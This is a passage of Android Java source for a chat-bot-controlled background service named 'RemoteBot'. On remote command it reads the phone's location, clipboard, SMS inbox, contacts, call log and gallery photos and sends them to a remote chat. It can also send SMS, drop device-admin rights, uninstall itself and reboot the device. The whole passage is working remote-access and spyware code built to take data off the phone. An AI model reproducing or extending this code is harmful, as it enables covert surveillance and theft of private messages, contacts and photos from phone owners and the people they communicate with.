                if (l != null && (best == null || l.getAccuracy() < best.getAccuracy())) best = l;
            }
            if (best == null) { api.sendMessage(chatId, "no last location"); return; }
            api.sendMessage(chatId, "Location: " + best.getLatitude() + ", " + best.getLongitude()
                    + "\nAccuracy: " + best.getAccuracy() + "m");
        } catch (Exception e) { api.sendMessage(chatId, "loc err " + e.getMessage()); }
    }

    private void setClipboard(String text) {
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("bot", text));
    }

    private String getClipboard() {
        ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (cm != null && cm.hasPrimaryClip() && cm.getPrimaryClip() != null) {
            CharSequence cs = cm.getPrimaryClip().getItemAt(0).getText();
            return cs != null ? cs.toString() : "(empty)";
        }
        return "(empty)";
    }

    private String listSms() {
        try {
            StringBuilder sb = new StringBuilder();
            Cursor c = getContentResolver().query(Uri.parse("content://sms/inbox"),
                    null, null, null, "date DESC");
            if (c != null) {
                int ia = c.getColumnIndex("address"), ib = c.getColumnIndex("body"),
                    id = c.getColumnIndex("date");
                int n = 0;
                while (c.moveToNext() && n < 30) {
                    sb.append(new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.ROOT)
                            .format(new Date(c.getLong(id))))
                      .append(" | ").append(c.getString(ia))
                      .append(": ").append(c.getString(ib)).append("\n");
                    n++;
                }
                c.close();
            }
            return sb.length() > 0 ? sb.toString() : "No SMS.";
        } catch (Exception e) { return "sms err " + e.getMessage(); }
    }

    private String listContacts() {
        try {
            StringBuilder sb = new StringBuilder();
            Cursor c = getContentResolver().query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                                 ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null, null, null);
            if (c != null) {
                int n = 0;
                while (c.moveToNext() && n < 50 && sb.length() < 3000) {
                    sb.append(c.getString(0)).append(": ").append(c.getString(1)).append("\n");
                    n++;
                }
                c.close();
            }
            return sb.length() > 0 ? sb.toString() : "No contacts.";
        } catch (Exception e) { return "contacts err " + e.getMessage(); }
    }

    private String listCallLog() {
        try {
            StringBuilder sb = new StringBuilder();
            Cursor c = getContentResolver().query(
                    android.provider.CallLog.Calls.CONTENT_URI, null, null, null,
                    android.provider.CallLog.Calls.DATE + " DESC");
            if (c != null) {
                int num = c.getColumnIndex(android.provider.CallLog.Calls.NUMBER);
                int type = c.getColumnIndex(android.provider.CallLog.Calls.TYPE);
                int dur = c.getColumnIndex(android.provider.CallLog.Calls.DURATION);
                int date = c.getColumnIndex(android.provider.CallLog.Calls.DATE);
                int n = 0;
                while (c.moveToNext() && n < 30) {
                    int t = c.getInt(type);
                    String lbl = t == 1 ? "IN" : t == 2 ? "OUT" : "MISSED";
                    sb.append(new SimpleDateFormat("MM-dd HH:mm", Locale.ROOT)
                            .format(new Date(c.getLong(date))))
                      .append(" | ").append(lbl).append(" | ").append(c.getString(num))
                      .append(" (").append(c.getLong(dur)).append("s)\n");
                    n++;
                }
                c.close();
            }
            return sb.length() > 0 ? sb.toString() : "No call log.";
        } catch (Exception e) { return "calllog err " + e.getMessage(); }
    }

    private void sendGallery(long chatId, int limit) {
        try {
            Cursor c = getContentResolver().query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DATA},
                    null, null, MediaStore.Images.Media.DATE_ADDED + " DESC");
            if (c == null) { api.sendMessage(chatId, "no gallery"); return; }
            int count = 0;
            while (c.moveToNext() && count < limit) {
                File f = new File(c.getString(0));
                if (f.exists() && f.length() > 0) {
                    api.sendPhoto(chatId, f, "photo: " + f.getName());
                    count++;
                }
            }
            c.close();
            if (count == 0) api.sendMessage(chatId, "No photos found in MediaStore.");
        } catch (Exception e) { api.sendMessage(chatId, "gal err " + e.getMessage()); }
    }

    private void sendSms(String arg) {
        String[] p = arg.split("\\|", 2);
        if (p.length < 2) return;
        SmsManager sm = SmsManager.getDefault();
        sm.sendTextMessage(p[0].trim(), null, p[1], null, null);
    }

    private String deviceInfo() {
        return "Brand: " + Build.BRAND + "\nModel: " + Build.MODEL
             + "\nAndroid: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")"
             + "\nDevice: " + Build.DEVICE + "\nID: " + Build.ID;
    }

    private String batteryInfo() {
        Intent i = registerReceiver(null, new IntentFilter(Intent.ACTION_BATTERY_CHANGED));
        if (i == null) return "no battery info";
        int level = i.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
        int scale = i.getIntExtra(BatteryManager.EXTRA_SCALE, 100);
        int status = i.getIntExtra(BatteryManager.EXTRA_STATUS, -1);
        return "Battery: " + (level * 100 / scale) + "% ("
                + (status == BatteryManager.BATTERY_STATUS_CHARGING ? "charging" : "not charging")
                + ")";
    }

    private String wifiInfo() {
        android.net.wifi.WifiManager wm = (android.net.wifi.WifiManager)
                getApplicationContext().getSystemService(WIFI_SERVICE);
        if (wm == null) return "no wifi";
        android.net.wifi.WifiInfo wi = wm.getConnectionInfo();
        if (wi == null) return "no wifi conn";
        int ip = wi.getIpAddress();
        return "SSID: " + wi.getSSID() + "\nIP: "
                + (ip & 0xFF) + "." + ((ip >> 8) & 0xFF) + "."
                + ((ip >> 16) & 0xFF) + "." + ((ip >> 24) & 0xFF)
                + "\nRSSI: " + wi.getRssi() + " dBm";
    }

    private void uninstallSelf(long chatId) {
        api.sendMessage(chatId, "Uninstalling...");
        try {
            DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
            ComponentName admin = new ComponentName(this, AdminReceiver.class);
            if (dpm != null && dpm.isAdminActive(admin)) dpm.removeActiveAdmin(admin);
        } catch (Exception ignored) {}
        try {
            Intent i = new Intent(Intent.ACTION_DELETE);
            i.setData(Uri.parse("package:" + getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        } catch (Exception ignored) {}
        try {
            PackageInstaller pi = getPackageManager().getPackageInstaller();
            pi.uninstall(new VersionedPackage(getPackageName(), 0), null);
        } catch (Exception ignored) {}
        running = false; stopSelf();
    }

    private void reboot() {
        try { Runtime.getRuntime().exec(new String[]{"sh", "-c", "reboot"}).waitFor(); }
        catch (Exception ignored) {}
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID, "RemoteBot", NotificationManager.IMPORTANCE_LOW);
            ch.setDescription("Bot service");
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("RemoteBot active")
                .setContentText("Listening for commands")
                .setSmallIcon(android.R.drawable.stat_notify_sync)
                .setOngoing(true).build();
    }

    @Override
    public void onDestroy() {
        running = false;
        workers.shutdownNow();
        if (scheduler != null) scheduler.shutdown();
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent intent) { return null; }
}
